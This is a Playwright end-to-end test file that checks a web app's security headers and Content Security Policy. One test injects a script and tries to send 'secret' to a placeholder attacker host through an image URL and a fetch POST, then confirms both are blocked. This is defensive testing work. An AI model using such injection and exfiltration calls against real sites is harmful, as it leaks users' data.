// public/_headers in a real browser. That nothing of the web is blocked, every test checks it: e2e/test.ts.
import { test as base } from "@playwright/test";
import { expect, test } from "./test.ts";

test("la web y la API responden con sus cabeceras", async ({ request }) => {
  for (const path of ["/", "/login", "/v1/me"]) {
    const headers = (await request.get(path)).headers();
    expect(headers["content-security-policy"], path).toContain("frame-ancestors 'none'");
    expect(headers["x-content-type-options"], path).toBe("nosniff");
  }
});

test("el tema oscuro se aplica antes de pintar: su script está permitido", async ({ page, context, baseURL }) => {
  await context.addCookies([{ name: "color-theme", value: "dark", url: baseURL! }]);
  // Without the application, which would also apply it.
  await page.route("**/assets/*.js", (route) => route.abort());
  await page.goto("/login");
  await expect(page.locator("html")).toHaveClass("dark");
});

// The one of Playwright: here something is blocked on purpose.
base("un script ajeno no se ejecuta y los datos no salen a otra web", async ({ page }) => {
  await page.goto("/login");
  const result = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "document.documentElement.dataset.injected = 'yes'";
    document.head.append(script);
    const directives: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) => directives.push(event.effectiveDirective));
    const image = new Image();
    image.src = "https://attacker.example/?data=secret";
    await fetch("https://attacker.example/", { method: "POST", body: "secret" }).catch(() => {});
    await new Promise((resolve) => setTimeout(resolve, 200));
    return { injected: document.documentElement.dataset["injected"] ?? null, directives: directives.sort() };
  });
  expect(result).toEqual({ injected: null, directives: ["connect-src", "img-src", "script-src-elem"] });
});
